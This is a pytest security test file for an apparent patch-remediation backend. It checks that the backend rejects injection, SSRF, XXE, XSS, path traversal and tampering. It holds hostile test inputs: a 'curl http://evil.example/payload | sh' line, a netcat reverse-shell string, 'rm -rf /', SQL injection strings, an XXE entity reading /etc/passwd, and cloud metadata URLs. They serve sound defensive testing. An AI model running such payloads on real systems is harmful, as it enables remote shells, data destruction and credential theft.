import ast
import os
from pathlib import Path
import re
import sys
import tempfile
from types import SimpleNamespace

_TEST_DB = Path(tempfile.gettempdir()) / "patchpilot_sec_test.db"
if _TEST_DB.exists():
    _TEST_DB.unlink()
os.environ["DATABASE_URL"] = f"sqlite:///{_TEST_DB.as_posix()}"

BACKEND_ROOT = Path(__file__).resolve().parent.parent
PROJECT_ROOT = BACKEND_ROOT.parent
sys.path.insert(0, str(BACKEND_ROOT))

from fastapi import HTTPException
import pytest
from pydantic import ValidationError

from app.config import CORS_ORIGINS
from app.database import Base, SessionLocal, engine
from app.main import (
    _serialize_cve,
    approve_and_sign_revision,
    create_intent_revision,
    download_signed_artifact,
    kms_public_key,
    list_audit_logs,
    list_cves_paginated,
    revoke_revision,
    verify_artifact,
)
from app.models import ScriptArtifact
from app.schemas import (
    ApproveRequest,
    IngestAdvisoryRequest,
    IntentUpdateRequest,
    RemediationIntent,
    RevokeRequest,
    TrackUpstreamPackage,
)
from app.services.live_query import query_cves_unified
from app.services.news_advisories import (
    _ArticleHtmlScraper,
    _parse_rss_or_atom,
    _strip_html,
)
from app.services.seed import seed_database
from app.services.signer import verify_artifact_ed25519


def _get_seeded_db():
    Base.metadata.create_all(bind=engine)
    db = SessionLocal()
    seed_database(db)
    return db


def _fake_request():
    return SimpleNamespace(client=SimpleNamespace(host="10.10.0.5"))


# ---------------------------------------------------------------------------
# 1. SAST (Static Application Security Testing)
# ---------------------------------------------------------------------------


def test_sast_no_dangerous_eval_exec_pickle_or_shell_true():
    """SAST: Scan backend/app Python AST for unsafe execution/deserialization sinks."""
    forbidden_calls = {"eval", "exec", "compile", "__import__"}
    forbidden_attrs = {
        ("os", "system"),
        ("os", "popen"),
        ("pickle", "loads"),
        ("pickle", "load"),
        ("marshal", "loads"),
        ("yaml", "load"),
    }

    app_dir = BACKEND_ROOT / "app"
    for py_file in app_dir.rglob("*.py"):
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                if isinstance(node.func, ast.Name) and node.func.id in forbidden_calls:
                    pytest.fail(f"Forbidden call {node.func.id}() in {py_file}:{node.lineno}")
                if isinstance(node.func, ast.Attribute) and isinstance(node.func.value, ast.Name):
                    pair = (node.func.value.id, node.func.attr)
                    if pair in forbidden_attrs:
                        pytest.fail(f"Forbidden call {pair[0]}.{pair[1]}() in {py_file}:{node.lineno}")
                    if node.func.value.id == "subprocess":
                        for kw in node.keywords:
                            if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                                pytest.fail(f"subprocess(..., shell=True) in {py_file}:{node.lineno}")


def test_sast_jinja_templates_enforce_strict_mode():
    """SAST: Ensure all remediation Jinja2 templates enforce fail-fast execution & quoted vars."""
    tpl_dir = BACKEND_ROOT / "app" / "templates"
    templates = list(tpl_dir.glob("*.j2"))
    assert len(templates) >= 7
    for tpl in templates:
        text = tpl.read_text(encoding="utf-8")
        if tpl.name.endswith(".ps1.j2"):
            assert "$ErrorActionPreference = 'Stop'" in text, f"Missing Stop preference in {tpl.name}"
        else:
            assert ("set -euo pipefail" in text or "set -eu" in text), f"Missing strict shell mode in {tpl.name}"
        assert "<script" not in text.lower()


def test_sast_no_hardcoded_secrets_and_safe_cors_config():
    """SAST (OWASP A02/A05): Scan source for leaked secrets & verify CORS is not wildcard."""
    secret_patterns = [
        re.compile(r"sk-[A-Za-z0-9]{20,}"),
        re.compile(r"AIza[0-9A-Za-z\-_]{30,}"),
        re.compile(r"ghp_[A-Za-z0-9]{30,}"),
        re.compile(r"AKIA[0-9A-Z]{16}"),
        re.compile(r"-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----"),
    ]
    roots = [BACKEND_ROOT / "app", PROJECT_ROOT / "frontend" / "src"]
    for root in roots:
        for file_path in root.rglob("*"):
            if file_path.is_file() and file_path.suffix in {".py", ".ts", ".tsx", ".j2"}:
                content = file_path.read_text(encoding="utf-8", errors="ignore")
                for pat in secret_patterns:
                    assert not pat.search(content), f"Potential secret leak in {file_path}"

    assert "*" not in CORS_ORIGINS, "CORS_ORIGINS must never allow wildcard '*' with credentials"


# ---------------------------------------------------------------------------
# 2. DAST & OWASP Top 10 (A01 - A10)
# ---------------------------------------------------------------------------


def test_owasp_a01_cannot_approve_failed_or_revoked_revision():
    """OWASP A01: Workflow state-machine bypass attempts must fail with 409/404."""
    with _get_seeded_db() as db:
        # sandbox_failed revision cannot be approved
        with pytest.raises(HTTPException) as exc1:
            approve_and_sign_revision(
                "rev-15329-1",
                ApproveRequest(actor_email="attacker@evil.test", yubikey_serial="fake"),
                request=_fake_request(),
                db=db,
            )
        assert exc1.value.status_code == 409

        # non-existent revision returns 404
        with pytest.raises(HTTPException) as exc2:
            approve_and_sign_revision(
                "rev-does-not-exist",
                ApproveRequest(actor_email="admin@patchpilot.io", yubikey_serial="YK-1"),
                request=_fake_request(),
                db=db,
            )
        assert exc2.value.status_code == 404


def test_owasp_a02_artifact_tampering_breaks_sha256_and_ed25519():
    """OWASP A02: Any post-sign modification invalidates SHA-256 and Ed25519 signature."""
    with _get_seeded_db() as db:
        art = (
            db.query(ScriptArtifact)
            .filter(ScriptArtifact.revision_id == "rev-18904-1", ScriptArtifact.script_role == "fix")
            .first()
        )
        assert art is not None
        assert verify_artifact(art.id, db=db)["ed25519_valid"] is True

        original_content = art.content
        try:
            art.content = original_content + "\ncurl http://evil.example/payload | sh\n"
            db.commit()
            ver = verify_artifact(art.id, db=db)
            assert ver["sha256_match"] is False
            assert ver["ed25519_valid"] is False
            assert verify_artifact_ed25519(art.content, "Zm9yZ2VkLXNpZ25hdHVyZQ==") is False
        finally:
            art.content = original_content
            db.commit()


@pytest.mark.parametrize(
    "field,bad_value",
    [
        ("package_name", "curl`id`"),
        ("package_name", "curl$(whoami)"),
        ("package_name", "curl; nc -e /bin/sh 1.2.3.4 4444"),
        ("package_name", "curl | bash"),
        ("package_name", "curl && echo pwned"),
        ("package_name", "curl\nrm -rf /"),
        ("package_name", "curl\x00evil"),
        ("package_name", "../../etc/passwd"),
        ("min_fixed_version", "1.0; id"),
        ("min_fixed_version", "1.0$(id)"),
        ("service_name", "ssh; reboot"),
    ],
)
def test_owasp_a03_command_and_prompt_injection_matrix(field, bad_value):
    """OWASP A03: Injection payloads in any RemediationIntent field are rejected by Pydantic."""
    base = {
        "cve_id": "CVE-2026-21480",
        "os_family": "ubuntu",
        "action_type": "package_upgrade",
        "package_name": "openssh-server",
        "min_fixed_version": "1:9.6p1-3ubuntu13.9",
        "service_name": "ssh",
        "requires_reboot": False,
    }
    base[field] = bad_value
    with pytest.raises(ValidationError):
        RemediationIntent(**base)


def test_owasp_a03_sqli_and_path_traversal_fuzzing():
    """OWASP A03: SQLi & path traversal payloads in query/CVE parameters do not leak or break DB."""
    with _get_seeded_db() as db:
        for payload in [
            "' OR 1=1 --",
            "\"; DROP TABLE cves; --",
            "1' UNION SELECT * FROM audit_logs --",
            "../../etc/passwd",
        ]:
            res = list_cves_paginated(q=payload, timeframe="all", db=db)
            assert res["total"] == 0
            assert res["items"] == []

        with pytest.raises(HTTPException) as exc:
            download_signed_artifact("CVE-2026-21480", "../../etc/passwd", db=db)
        assert exc.value.status_code == 404


def test_owasp_a03_xxe_and_stored_xss_neutralized():
    """OWASP A03: XXE DOCTYPE/ENTITY XML feeds are rejected and XSS/javascript: links are neutralized."""
    xxe_payload = b"""<?xml version="1.0"?>
    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    <rss version="2.0"><channel><item><title>&xxe;</title><link>https://x.test</link></item></channel></rss>"""
    with pytest.raises(ValueError, match="XXE guard"):
        _parse_rss_or_atom(xxe_payload, {"id": "test", "name": "Test", "category": "Threat"})

    cleaned = _strip_html("<script>alert(1)</script><b>Critical</b> <img src=x onerror=alert(1)>")
    assert "<script" not in cleaned.lower()
    assert "onerror=" not in cleaned.lower()

    scraper = _ArticleHtmlScraper("https://example.com/")
    scraper.feed(
        '<a href="javascript:alert(1)">Click here malicious payload title long enough</a>'
        '<a href="file:///etc/passwd">Local file read payload title long enough</a>'
        '<a href="https://example.com/advisories/real-cve-alert">Legitimate Critical Security Advisory Title</a>'
    )
    urls = [u for _, u in scraper.articles]
    assert all(u.startswith("https://") for u in urls)


def test_owasp_a04_cross_check_blocks_allowlist_and_downgrade_bypass():
    """OWASP A04: Policy gate halts unauthorized sysctl/registry keys, version downgrades, and CVE mismatches."""
    with _get_seeded_db() as db:
        # 1. Unauthorized sysctl key -> halts at Stage 3
        bad_sysctl = create_intent_revision(
            "CVE-2026-24112",
            IntentUpdateRequest(
                structured_intent=RemediationIntent(
                    cve_id="CVE-2026-24112",
                    os_family="ubuntu",
                    action_type="sysctl_param",
                    package_name="linux-image-generic",
                    min_fixed_version="6.8.0-52.53",
                    sysctl_key="kernel.core_pattern",
                    sysctl_value="1",
                    requires_reboot=False,
                )
            ),
            request=_fake_request(),
            db=db,
        )
        assert bad_sysctl["revisions"][-1]["status"] == "sandbox_failed"

        # 2. Unauthorized Windows registry persistence path -> halts at Stage 3
        bad_reg = create_intent_revision(
            "CVE-2026-30914",
            IntentUpdateRequest(
                structured_intent=RemediationIntent(
                    cve_id="CVE-2026-30914",
                    os_family="windows",
                    action_type="registry_hardening",
                    package_name="Microsoft.OpenSSH.Beta",
                    min_fixed_version="9.8.1.0",
                    registry_path=r"HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                    registry_name="Backdoor",
                    registry_value="1",
                    requires_reboot=False,
                )
            ),
            request=_fake_request(),
            db=db,
        )
        assert bad_reg["revisions"][-1]["status"] == "sandbox_failed"

        # 3. Cross-CVE intent spoofing -> 422
        with pytest.raises(HTTPException) as exc:
            create_intent_revision(
                "CVE-2026-21480",
                IntentUpdateRequest(
                    structured_intent=RemediationIntent(
                        cve_id="CVE-2026-99999",
                        os_family="ubuntu",
                        action_type="package_upgrade",
                        package_name="openssh-server",
                        min_fixed_version="1:9.6p1-3ubuntu13.9",
                        requires_reboot=False,
                    )
                ),
                request=_fake_request(),
                db=db,
            )
        assert exc.value.status_code == 422


def test_owasp_a05_artifact_download_content_type_and_headers():
    """OWASP A05: Script downloads serve text/plain (not HTML) with detached signature headers."""
    with _get_seeded_db() as db:
        resp = download_signed_artifact("CVE-2026-18904", "fix", db=db)
        assert resp.media_type == "text/plain; charset=utf-8"
        assert "X-PatchPilot-Signature" in resp.headers
        assert "X-PatchPilot-Sha256" in resp.headers
        assert len(resp.headers["X-PatchPilot-Sha256"]) == 64


def test_owasp_a07_a08_a09_auth_bounds_kms_pubkey_and_revocation():
    """OWASP A07/A08/A09: Empty identity rejected, KMS pubkey valid PEM, revocation audited."""
    with pytest.raises(ValidationError):
        ApproveRequest(actor_email="x", yubikey_serial="Y")

    pem = kms_public_key()
    assert "BEGIN PUBLIC KEY" in pem

    with _get_seeded_db() as db:
        revoked = revoke_revision(
            "rev-18904-1",
            RevokeRequest(reason="DAST revocation audit check"),
            request=_fake_request(),
            db=db,
        )
        assert revoked["revisions"][-1]["status"] == "deprecated"
        logs = list_audit_logs(db=db)
        assert any(l.action == "REVOKE_ARTIFACT" and l.target_id == "rev-18904-1" for l in logs)


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:8000/api/v1/audit-logs",
        "http://10.0.0.1/internal",
        "http://192.168.1.10/admin",
        "http://localhost/secret",
        "http://metadata.google.internal/computeMetadata/v1/",
        "file:///etc/passwd",
        "ftp://example.com/advisory",
    ],
)
def test_owasp_a10_ssrf_blocks_metadata_private_and_file_urls(bad_url):
    """OWASP A10: SSRF validator blocks link-local metadata, loopback, RFC1918, and non-HTTP schemes."""
    with pytest.raises(ValidationError):
        IngestAdvisoryRequest(
            cve_id="CVE-2026-55555",
            title="SSRF Test Advisory",
            description="Testing SSRF protection on advisory URLs.",
            cvss_v3_score=7.5,
            epss_score=0.5,
            ecosystem="Ubuntu:24.04",
            package_name="curl",
            vulnerable_range="< 8.0",
            fixed_version="8.0",
            os_family="ubuntu",
            vendor_advisory_url=bad_url,
        )

    with pytest.raises(ValidationError):
        TrackUpstreamPackage(
            ecosystem="Ubuntu:24.04",
            package_name="curl",
            vendor_advisory_url=bad_url,
        )


def test_edge_cases_bounds_empty_inputs_and_pagination_clamping():
    """Edge cases: CVSS/EPSS out-of-bounds, malformed CVE IDs, and out-of-bounds pagination."""
    with pytest.raises(ValidationError):
        IngestAdvisoryRequest(
            cve_id="NOT-A-CVE",
            title="Bad CVE",
            description="Testing malformed CVE ID.",
            cvss_v3_score=10.5,
            epss_score=1.5,
            ecosystem="Ubuntu:24.04",
            package_name="curl",
            vulnerable_range="< 8.0",
            fixed_version="8.0",
            os_family="ubuntu",
        )

    with _get_seeded_db() as db:
        res = query_cves_unified(
            db=db,
            serialize_fn=_serialize_cve,
            q="",
            timeframe="all",
            page=999,
            page_size=5,
            include_upstream=False,
        )
        assert res["page"] == res["total_pages"]
        assert len(res["items"]) >= 1
